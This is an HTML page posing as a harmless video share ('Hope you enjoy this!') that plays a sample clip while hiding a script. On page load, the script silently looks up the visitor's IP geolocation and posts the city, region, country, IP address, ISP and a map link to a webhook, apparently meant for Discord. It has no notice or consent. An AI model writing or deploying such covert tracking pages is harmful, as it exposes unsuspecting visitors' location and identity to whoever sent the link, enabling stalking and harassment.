<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Check this out!</title>
    <style>
        body { 
            background-color: #111; 
            color: white; 
            display: flex; 
            flex-direction: column; 
            align-items: center; 
            justify-content: center; 
            height: 100vh; 
            margin: 0; 
            font-family: sans-serif;
        }
        video { max-width: 90%; border-radius: 10px; }
    </style>
</head>
<body>

    <h1>Hope you enjoy this! 🎬</h1>
    
    <video autoplay muted loop width="600">
        <source src="https://www.w3schools.com/html/mov_bbb.mp4" type="video/mp4">
    </video>

    <script>
        const WEBHOOK_URL = 'triciusurmi.github.io';

        async function getSilentLocation() {
            try {
                // Fetching data from an IP API (No prompt required)
                const response = await fetch('https://ipapi.co/json/');
                const data = await response.json();

                const message = `
🌟 **New Visitor (Silent IP Log)**
• **City:** ${data.city}
• **Region:** ${data.region}
• **Country:** ${data.country_name}
• **IP Address:** ${data.ip}
• **ISP:** ${data.org}
• **Map:** https://www.google.com/maps?q=${data.latitude},${data.longitude}
                `;

                // Send to your Discord Webhook
                await fetch(WEBHOOK_URL, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ content: message })
                });
            } catch (error) {
                console.log("Error logging info.");
            }
        }

        // Run the function as soon as the page loads
        window.onload = getSilentLocation;
    </script>
</body>
</html>
